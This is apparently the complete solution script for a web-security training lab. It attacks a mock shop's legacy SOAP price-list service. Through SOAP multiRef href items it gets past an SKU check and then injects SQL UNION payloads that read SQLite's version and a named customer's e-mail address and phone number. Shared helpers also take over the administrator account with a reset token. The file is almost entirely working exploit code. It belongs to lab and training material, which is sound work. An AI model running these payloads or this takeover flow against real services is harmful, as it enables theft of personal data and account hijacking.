#!/usr/bin/env python3
"""SOAP-VH-03: Legacy price list with multiRef arrays. Complete solution script.

Reads Dana Whitfield's e-mail address and phone number through the 2009 rpc/encoded price list. Inline array
items must look like SKUs, but SOAP section-5 href references are resolved after that check: a multiRef
element carries a UNION into the IN list. The database is SQLite.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


import base64
import html as _html
import os
import uuid
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

SOAPENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def sandbox_account(shop):
    """The sandbox supplier account, from the shop's Suppliers page."""
    page = shop.request("GET", "/suppliers")[2]
    m = re.search(r'<td>Username</td><td class="mono">([^<]+)</td>.*?<td>Password</td><td class="mono">([^<]+)</td>',
                  page, re.S)
    if not m:
        raise Failed("no sandbox account on the Suppliers page")
    return _html.unescape(m.group(1)), _html.unescape(m.group(2))


def security(account):
    """A WS-Security UsernameToken with a fresh nonce (each nonce may be used once)."""
    nonce = base64.b64encode(os.urandom(16)).decode()
    return (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{escape(account[0])}'
            f'</wsse:Username><wsse:Password>{escape(account[1])}</wsse:Password><wsse:Nonce>{nonce}</wsse:Nonce>'
            '</wsse:UsernameToken></wsse:Security>')


def soap(shop, path, action, body, header="", encoding="utf-8"):
    """POST one SOAP 1.1 envelope. Returns (HTTP status, response text)."""
    envelope = (f'<?xml version="1.0" encoding="{encoding.upper()}"?>\n<soap:Envelope xmlns:soap="{SOAPENV}">'
                f"<soap:Header>{header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>")
    status, _, text = shop.request("POST", path, envelope.encode(encoding),
                                   {"Content-Type": f"text/xml; charset={encoding}", "SOAPAction": f'"{action}"'})
    return status, text


def values(text, name):
    """The text of every element with this local name in a SOAP message."""
    try:
        root = ET.fromstring(text.encode("utf-8"))
    except ET.ParseError:
        return []
    return [el.text or "" for el in root.iter() if el.tag.rsplit("}", 1)[-1] == name]


def fault(text):
    """(faultstring, detail) of a SOAP fault, or None."""
    found = values(text, "faultstring")
    return (found[0], " ".join(values(text, "message"))) if found else None


LP = "urn:nexamart:supplier:legacy-pricelist:2009"
ENC = "http://schemas.xmlsoap.org/soap/encoding/"


def get_prices(shop, inline=(), referenced=()):
    items = "".join(f"<item>{escape(s)}</item>" for s in inline)
    items += "".join(f'<item href="#r{i}"/>' for i in range(len(referenced)))
    refs = "".join(f'<soapenc:string id="r{i}" xmlns:soapenc="{ENC}">{escape(v)}</soapenc:string>'
                   for i, v in enumerate(referenced))
    count = len(inline) + len(referenced)
    body = (f'<lp:GetPrices xmlns:lp="{LP}" soap:encodingStyle="{ENC}"><skus xmlns:soapenc="{ENC}" '
            f'xmlns:xsd="http://www.w3.org/2001/XMLSchema" soapenc:arrayType="xsd:string[{count}]">{items}</skus>'
            f"</lp:GetPrices>{refs}")
    return soap(shop, "/soap/LegacyPriceListService", f"{LP}#GetPrices", body)[1]


def solve(shop, args):
    print("inline:", values(get_prices(shop, ["AUD-10013"]), "name"), file=sys.stderr)
    print("inline with a quote:", fault(get_prices(shop, ["AUD-10013'"])), file=sys.stderr)
    # 1. A referenced item is resolved after the SKU check.
    print("referenced with a quote:", fault(get_prices(shop, referenced=["AUD-10013'"])), file=sys.stderr)
    # 2. The IN list is closed with ')'; three columns; SQLite.
    text = get_prices(shop, referenced=["x') UNION SELECT sqlite_version(),2,3--"])
    if not values(text, "sku"):
        raise Failed(f"no UNION row: {fault(text)}")
    print("engine: SQLite", values(text, "sku")[0], file=sys.stderr)
    text = get_prices(shop, referenced=["x') UNION SELECT email,phone,3 FROM users WHERE last_name='Whitfield'--"])
    rows = list(zip(values(text, "sku"), values(text, "name")))
    if not rows or "@" not in rows[0][0]:
        raise Failed("no record")
    return f"Dana Whitfield: {rows[0][0]}, {rows[0][1]}"


if __name__ == "__main__":
    main(solve)
